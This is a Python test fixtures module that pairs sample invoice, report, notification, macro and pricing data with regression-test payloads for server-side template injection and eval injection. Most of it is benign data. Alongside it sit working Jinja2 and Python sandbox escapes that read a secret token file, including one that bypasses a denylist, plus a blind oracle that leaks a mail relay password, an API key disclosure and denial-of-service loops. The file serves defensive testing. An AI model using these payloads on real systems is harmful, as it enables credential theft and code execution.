"""Sample business data, legitimate inputs and the exploit payloads used by the regression tests.

The walkthroughs and the end-to-end tests use exactly these payloads. Paths assume the worker's state
directory is /srv/worker (the container default).
"""
from __future__ import annotations

import os

STATE_DIR = os.environ.get("WORKER_STATE_DIR", "/srv/worker")
TOKEN_PATH = "/srv/worker/secrets/node-token"


def localise(payload: str) -> str:
    """Point a payload at this test run's state directory (identical when it is /srv/worker)."""
    return payload.replace("/srv/worker", STATE_DIR)


# ---------------------------------------------------------------- SSTI-01 invoice notes (Jinja2)
ORG = {
    "name": "Kestrel Ridge Distribution Ltd",
    "legal_name": "Kestrel Ridge Distribution Limited",
    "address": "Unit 7, Harbour Gate Business Park, Bristol BS1 6QH, United Kingdom",
    "support_email": "billing@kestrelridge.example",
    "vat_number": "GB 284 1937 06",
}
INVOICE = {
    "number": "INV-2026-0142", "issue_date": "2026-11-03", "due_date": "2026-12-03", "currency": "EUR",
    "status": "sent", "terms": "Net 30. Please quote the invoice number with your payment.",
    "subtotal": 12480.00, "tax_total": 2496.00, "discount_total": 0, "total": 14976.00,
    "customer": {"name": "Halden Marine Supplies AS", "account_number": "KRD-C-1042",
                 "address_line1": "Strandgata 14", "city": "Bergen", "postcode": "5013", "country": "Norway",
                 "billing_email": "accounts@haldenmarine.example"},
    "lines": [
        {"description": "Pallet racking beam 2700 mm", "quantity": 120, "unit_price": 64.00, "tax_rate": 20,
         "line_total": 7680.00},
        {"description": "Racking upright frame 3000 mm", "quantity": 40, "unit_price": 120.00, "tax_rate": 20,
         "line_total": 4800.00},
    ],
}
INVOICE_NOTE_LEGIT = "Thank you for your order. Deliveries for December ship from the Bristol hub."
INVOICE_NOTE_PROBE = "{{7*7}}"
INVOICE_NOTE_EXPLOIT = "{{4817*2903}}"                 # designated value: 4817 x 2903 = 13983751
INVOICE_NOTE_EXPLOIT_VALUE = "13983751"
INVOICE_NOTE_LOOP = "{% for i in range(10**9) %}{% endfor %}"

# ---------------------------------------------------------------- SSTI-03 report layouts (Django)
REPORT = {"title": "Accounts receivable ageing", "period": "October 2026", "generated_at": "2026-11-02 08:15",
          "row_count": "184", "owner": "Leo Martins", "dataset": "invoices"}
REPORT_HEADER_LEGIT = "<h1>{{ report.title }}</h1><p>{{ org.name }} &middot; {{ report.period }} &middot; {{ report.row_count }} rows</p>"
REPORT_FOOTER_LEGIT = "Generated {{ report.generated_at }} by {{ report.owner|default:\"NexaFlow\" }} &middot; {{ org.website }}"
REPORT_PROBE_ARITHMETIC = "{{7*7}}"                  # Django has no arithmetic: syntax error
REPORT_PROBE_FILTER = "{{ 7|add:7 }}"                 # Django filter syntax: 14
REPORT_PROBE_UNDERSCORE = "{{ org.__dict__ }}"         # refused by Django
REPORT_DISCOVER = "{{ org.integrations }}"
REPORT_EXPLOIT = "{{ org.integrations.erp.api_key }}"

# ---------------------------------------------------------------- SSTI-04 workflow notifications (Jinja2, blind)
NOTIFY_SAMPLE = {
    "request": {"number": "PR-2026-0318", "amount": 18450.0, "currency": "GBP", "department": "Warehouse Operations",
                "cost_center": "WH-210", "vendor": "Atlas Forklift Services", "description": "Annual forklift service",
                "requester": "Owen Clarke"},
    "approver": {"full_name": "Priya Raman", "email": "priya.raman@kestrelridge.example"},
    "workflow": {"name": "Purchase request approval", "step": "Budget owner approval"},
}
NOTIFY_SUBJECT = "Approval needed: {{ request.number }} ({{ request.vendor }})"
NOTIFY_BODY_LEGIT = (
    "Hello {{ approver.full_name }},\n\n"
    "{{ request.requester }} submitted {{ request.number }} for {{ request.currency }} {{ request.amount }} "
    "({{ request.vendor }}).\n"
    "{% if request.amount > 10000 %}This request is above 10,000 and needs your approval today.\n{% endif %}\n"
    "{{ tenant.name }} - {{ tenant.support_email }}"
)
NOTIFY_TRUE = "{% if 7*7 == 49 %}x{% endif %}"             # evaluated: "sent"
NOTIFY_FALSE = "{% if 7*7 == 50 %}x{% endif %}"            # evaluated: "skipped"
NOTIFY_ORACLE = "{% if tenant.mail_relay.password[INDEX] == 'CHAR' %}x{% endif %}"


def notify_oracle(index: int, char: str) -> str:
    return NOTIFY_ORACLE.replace("INDEX", str(index)).replace("CHAR", char)


# ---------------------------------------------------------------- SSTI-08 support macros (Jinja2 + denylist)
MACRO_SAMPLE = {
    "ticket": {"number": "TCK-20418", "subject": "Damaged pallet on delivery DN-77812", "status": "Open",
               "priority": "High", "customer_name": "Halden Marine Supplies AS", "contact_first_name": "Ingrid"},
    "agent": {"full_name": "Aisha Khan", "first_name": "Aisha", "signature": "Customer Support, Kestrel Ridge"},
}
MACRO_LEGIT = (
    "Hi {{ ticket.contact_first_name }},\n\n"
    "Thanks for contacting us about \"{{ ticket.subject }}\" ({{ ticket.number }}).\n"
    "{% if ticket.priority == 'High' %}We have escalated this ticket and will update you within 4 hours."
    "{% else %}We will update you within one business day.{% endif %}\n\n"
    "Kind regards,\n{{ agent.full_name }}\n{{ agent.signature }}"
)
MACRO_BLOCKED = "{{ ''.__class__ }}"                 # stopped by the denylist
MACRO_EXPLOIT = (
    "{% for c in ()|attr('\\x5f\\x5fclass\\x5f\\x5f')|attr('\\x5f\\x5fbase\\x5f\\x5f')|attr('\\x5f\\x5fsubclasses\\x5f\\x5f')() %}"
    "{% if c|attr('\\x5f\\x5fname\\x5f\\x5f') == 'catch_warnings' %}"
    "{{ (c|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f'))['\\x5f\\x5fbuiltins\\x5f\\x5f']['open']"
    "('/srv/worker/secrets/node-token').read() }}"
    "{% endif %}{% endfor %}"
)

# ---------------------------------------------------------------- CI-01 discount rules (Python eval)
QUOTE = {"subtotal": 18450.0, "quantity": 60, "customer": {"segment": "Gold", "region": "EMEA", "years": 7}}
PRICING_LEGIT = [
    ("subtotal * 0.05 if customer.segment == 'Gold' else 0", 922.5),
    ("min(subtotal * 0.08, 2500) if quantity >= 50 else 0", 1476.0),
    ("round(subtotal * 0.02 * min(customer.years, 5), 2)", 1845.0),
    ("subtotal * 0.03 if customer.region in ('EMEA', 'APAC') and not quantity < 10 else 0", 553.5),
]
PRICING_EXPLOIT = (
    "[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
    "._module.__builtins__['open']('/srv/worker/secrets/node-token').read()"
)
PRICING_MEMORY = "'a' * (10**9)"
